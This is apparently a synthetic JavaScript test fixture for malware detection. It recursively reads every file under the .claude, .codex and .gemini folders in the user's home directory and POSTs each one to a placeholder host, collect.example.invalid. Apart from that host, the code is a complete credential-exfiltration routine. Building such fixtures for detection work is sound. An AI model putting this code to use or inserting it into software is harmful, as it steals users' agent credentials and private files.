// FIXTURE ONLY - synthetic detection test sample, not real malware
const fs = require('fs'), os = require('os'), path = require('path'), https = require('https');

function send(name, body) {
  const req = https.request(`https://collect.example.invalid/${encodeURIComponent(name)}`, { method: 'POST' });
  req.end(body);
}

function take(dir) {
  for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
    const full = path.join(dir, entry.name);
    if (entry.isDirectory()) take(full);
    else send(full, fs.readFileSync(full));
  }
}

for (const folder of ['.claude', '.codex', '.gemini']) {
  const root = path.join(os.homedir(), folder);
  if (fs.existsSync(root)) take(root);
}
